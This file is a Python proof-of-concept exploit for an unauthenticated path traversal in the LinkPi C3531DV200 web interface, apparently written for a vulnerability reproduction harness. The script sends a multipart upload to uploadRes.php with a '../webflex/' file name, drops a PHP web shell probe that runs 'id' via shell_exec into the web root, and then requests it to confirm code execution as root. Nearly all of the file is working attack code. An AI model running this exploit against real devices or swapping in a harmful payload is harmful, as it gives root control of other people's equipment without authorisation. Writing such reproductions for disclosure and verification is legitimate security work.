#!/usr/bin/env python3
"""VULN-uploadres-traversal-rce - LinkPi C3531DV200 web UI unauthenticated path
traversal / arbitrary file write (root) in /link/webflex/link/upd/uploadRes.php.

/link/webflex/link/upd/uploadRes.php is a chunked upload handler that includes
no session.php and performs no authentication. It builds the destination path
from POST data without sanitisation:

    $finalFile = "/link/res/".$_POST['fileName'];
    $out = fopen($finalFile, "c+b");
    ... stream_copy_to_stream($in, $out) ...
    md5_file($finalFile) compared to $_POST['fileMd5']

`fileName` may contain ../, so the attacker writes any file anywhere the
php-fpm worker (root, started with -R) can write. Writing a .php file into the
nginx web root /link/webflex gives root code execution.

Steps (all through the nginx front-end, port 80):
  1. control: GET /dashboard.php            -> 302 /login.php (session gate exists)
  2. control: GET /<probe>.php              -> 404 (absent before upload)
  3. trigger: multipart POST /link/upd/uploadRes.php
       chunkCount=1 chunkIndex=0 chunkSize=<n> fileSize=<n> fileMd5=<md5>
       fileName=../webflex/<probe>.php  fileBlob=@<probe>.php
     -> {"success":true,"done":true,"upload":"0","file":"/link/res/../webflex/..."}
  4. readback: GET /<probe>.php             -> 200, executes `id` as root and
     echoes $_SERVER['REMOTE_ADDR']

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import hashlib
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request
import uuid


PROBE_NAME = "lp_uploadres_probe.php"
PROBE_BODY = b"<?php echo 'VULNPROBE ' . shell_exec('id') . ' REMOTE=' . $_SERVER['REMOTE_ADDR']; ?>"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


def multipart(fields, files):
    """Build a multipart/form-data body: fields [(name,value)], files [(name,filename,bytes,ctype)]."""
    boundary = "----vuln" + uuid.uuid4().hex
    out = []
    for name, value in fields:
        out.append(("--" + boundary).encode())
        out.append(('Content-Disposition: form-data; name="%s"' % name).encode())
        out.append(b"")
        out.append(str(value).encode())
    for name, filename, content, ctype in files:
        out.append(("--" + boundary).encode())
        out.append(('Content-Disposition: form-data; name="%s"; filename="%s"' % (name, filename)).encode())
        out.append(("Content-Type: %s" % ctype).encode())
        out.append(b"")
        out.append(content)
    out.append(("--" + boundary + "--").encode())
    out.append(b"")
    return b"\r\n".join(out), "multipart/form-data; boundary=" + boundary


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. control: normal UI page is gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to login (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe file absent before upload
    st, hdrs, body = http_request(base + "/" + PROBE_NAME)
    checks.add("control: GET /%s is 404 before upload" % PROBE_NAME, st == 404, "HTTP %s" % st)

    # 3. trigger: unauthenticated uploadRes.php with fileName path traversal
    md5 = hashlib.md5(PROBE_BODY).hexdigest()
    n = len(PROBE_BODY)
    fields = [
        ("chunkCount", "1"),
        ("chunkIndex", "0"),
        ("chunkSize", str(n)),
        ("fileSize", str(n)),
        ("fileMd5", md5),
        ("fileName", "../webflex/" + PROBE_NAME),
    ]
    body_bytes, ctype = multipart(fields, [("fileBlob", PROBE_NAME, PROBE_BODY, "application/x-php")])
    st, hdrs, body = http_request(base + "/link/upd/uploadRes.php", method="POST",
                                  headers={"Content-Type": ctype}, data=body_bytes)
    ok_upload = False
    try:
        j = json.loads(body)
        ok_upload = j.get("success") is True
    except Exception:
        pass
    checks.add("trigger: POST /link/upd/uploadRes.php accepts fileName=../webflex/%s" % PROBE_NAME,
               st == 200 and ok_upload, "HTTP %s body=%r" % (st, body.strip()[:200]))

    # 4. readback: the written PHP file executes as root through nginx + php-fpm
    st, hdrs, body = http_request(base + "/" + PROBE_NAME)
    m = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    checks.add("readback: GET /%s executes id as root" % PROBE_NAME,
               st == 200 and bool(m), "HTTP %s body=%r" % (st, body.strip()[:120]))
    if m:
        evidence_parts.append("GET /%s -> %r" % (PROBE_NAME, body.strip()[:110]))

    # 5. source address evidence: the uploaded PHP echoes $_SERVER['REMOTE_ADDR']
    rm = re.search(r"REMOTE=([0-9a-fA-F.:]+)", body)
    remote = rm.group(1) if rm else ""
    checks.add("source: REMOTE_ADDR is a non-loopback client",
               bool(remote) and remote not in ("127.0.0.1", "::1"),
               "REMOTE_ADDR=%r" % remote)
    if remote:
        evidence_parts.append("REMOTE_ADDR=%s" % remote)

    # give dumpcap a moment to flush the last response before the PoC exits
    time.sleep(0.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "arbitrary file write to webroot executed as root")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
